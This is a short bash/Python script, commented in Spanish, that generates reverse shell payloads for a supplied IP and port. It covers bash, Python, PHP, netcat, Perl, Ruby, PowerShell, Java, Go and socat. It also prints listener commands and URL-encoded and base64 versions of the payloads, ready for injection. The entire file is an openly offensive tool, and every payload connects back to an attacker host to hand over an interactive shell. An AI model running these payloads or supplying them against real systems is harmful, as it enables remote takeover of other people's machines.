#!/bin/bash
# revshell_gen.sh — Genera reverse shells para distintos lenguajes
# Uso: ./revshell_gen.sh <ip> <port> <type>

IP="$1"
PORT="$2"
TYPE="${3:-bash}"

python3 << PYEOF
import json

ip = "$IP"
port = "$PORT"
stype = "$TYPE"

shells = {
    "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
    "bash_196": f"0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196",
    "python3": f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    "python2": f"python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    "php": f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_system": f"php -r '$sock=fsockopen(\"{ip}\",{port});system(\"/bin/bash -i <&3 >&3 2>&3\");'",
    "netcat": f"nc -e /bin/sh {ip} {port}",
    "netcat_noe": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "perl": f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "ruby": f"ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{ip}\",\"{port}\");loop{{c.gets.chomp!;(cmd=c.gets.chomp!).empty? || IO.popen(cmd,\"r\"){{|io|c.print io.read}}}}'",
    "powershell": f"powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"",
    "java": f"r = Runtime.getRuntime()\\np = r.exec([\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/{ip}/{port};cat <&5 | while read line; do $line 2>&5 >&5; done\"] as String[])\\np.waitFor()",
    "golang": f"echo 'package main;import\"os/exec\";import\"net\";func main(){{c,_:=net.Dial(\"tcp\",\"{ip}:{port}\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}' > /tmp/r.go && go run /tmp/r.go",
    "socat": f"socat TCP:{ip}:{port} EXEC:/bin/sh",
}

# Generar listener
listeners = {
    "nc":      f"nc -lvnp {port}",
    "socat":   f"socat -d -d TCP-LISTEN:{port} STDOUT",
    "ncat_ssl": f"ncat --ssl -lvnp {port}",
}

if stype == "all":
    result = {
        "status": "ok",
        "ip": ip,
        "port": port,
        "shells": shells,
        "listeners": listeners
    }
else:
    shell_cmd = shells.get(stype, shells["bash"])
    result = {
        "status": "ok",
        "type": stype,
        "ip": ip,
        "port": port,
        "command": shell_cmd,
        "listener": listeners["nc"],
        "url_encoded": shell_cmd.replace(" ", "%20").replace(";", "%3B").replace("&", "%26"),
        "base64": __import__("base64").b64encode(shell_cmd.encode()).decode()
    }

print(json.dumps(result))
PYEOF
